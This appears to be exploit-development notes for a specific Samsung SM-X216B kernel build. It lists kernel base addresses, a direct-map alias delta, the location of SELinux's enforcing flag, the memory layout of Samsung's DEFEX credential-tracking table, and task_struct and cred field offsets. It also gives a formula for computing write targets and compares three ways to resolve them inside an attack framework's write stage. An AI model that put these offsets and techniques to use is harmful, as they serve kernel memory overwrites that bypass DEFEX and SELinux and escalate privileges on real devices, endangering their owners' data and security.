# SM-X216B (gta9p) X216BXXU9EYL5 — DEFEX W1d Alias & Offsets

## 1. Kernel & Memory Layout Values (EYL5)

- **Device / Kernel**: Samsung SM-X216B (`gta9p`), `6.1.128-android14-11-32532371-abX216BXXU9EYL5`
- **`_text` base**: `0xffffffc008000000` (KASLR slide = `0` in live dump)
- **`page_offset_base`**: `0xffffff8000000000`
- **`kernel_phys_load`**: `0xa0000000`
- **`phys_offset`**: `0x80000000` (`delta = 0x20000000`)
- **Image-to-direct-map alias delta**: `0x3FE8000000`
  - `0xffffffc00a37df78 - 0xffffff802237df78 = 0x3FE8000000` (`selinux_state.enforcing`)
  - `0xffffffc00a0bf680 - 0xffffff80220bf680 = 0x3FE8000000` (`init_task`)
- **`pid_max`**: `32768` (all Android PIDs/TGIDs are Tier 1)

### DEFEX `creds_hash` `.bss` Layout

- `tier2[32768]`: `0xffffffc00a3c2538 .. 0xffffffc00a402537` (`0x40000` B, `hlist_node*` buckets)
- `tier1[32769]`: `0xffffffc00a402538 .. 0xffffffc00a44253f` (`0x40008` B, `defex_task_creds*` slots)
- `stash_cnt`: `0xffffffc00a442540`
- `kmem_cache*`: `0xffffffc00a442550`
- `stash[102]`: `0xffffffc00a442558 .. 0xffffffc00a442887`
- `creds_lock`: `0xffffffc00a442888`
- `global_features_status`: `0xffffffc009643a84` (`+0x01643a84`, u32) — **do not** 8-byte zero (adjacent to `rules_primary_data` at `0xffffffc009643a88`)
- `creds_fast_hash_ready`: `0xffffffc00964ba88` (`+0x0164ba88`)

### `task_struct` & `cred` Offsets (BTF)

- `task_struct`: `real_cred = 0x830`, `cred = 0x838`, `pid = 0x630`, `tgid = 0x634`, `comm = 0x848`, `seccomp = 0x900`
- `cred`: `uid = 0x04`, `securebits = 0x24`, `caps = 0x28`, `security = 0x78`

### W1d Tier-1 Slot Formula

```cpp
slot  = 0xffffffc00a402538ULL + (static_cast<uint64_t>(tgid) << 3);
alias = slot - 0x3FE8000000ULL;
```

## 2. Comparison of Alias Resolution Options

| Option | How it works | Pros | Cons |
| --- | --- | --- | --- |
| **Option 1** (manual offset in W1d) | `target = slot - 0x3FE8000000ULL` | Zero blast radius; no dependency on `data_alias` or shared code; matches `0x3FE8000000` on EYL5. | Hardcoded to EYL5's `page_offset_base` / `_text` / `kernel_phys_load - phys_offset` delta. |
| **Option 2** (`session.addresses.data_alias(slot)`) | `ResolvedAddresses::data_alias_checked`: `(kernel_phys_load + (image - KIMAGE_TEXT_BASE) - phys_offset) \| P0_PAGE_OFFSET` | Already covers `.bss` (no `_edata` range guard); uses per-profile `kernel_phys_load` and `phys_offset`. | Relies on `ResolvedAddresses` having `kernel_phys_load` and `phys_offset` populated. |
| **Option 3** (direct physical write path) | `phys = kernel_phys_load + (slot - _text)` | Bypasses VA alias conversion entirely. | Doesn't fit `retry_write_stage` (which expects a direct-map VA and checks `attack::in_direct_map(target)`). |
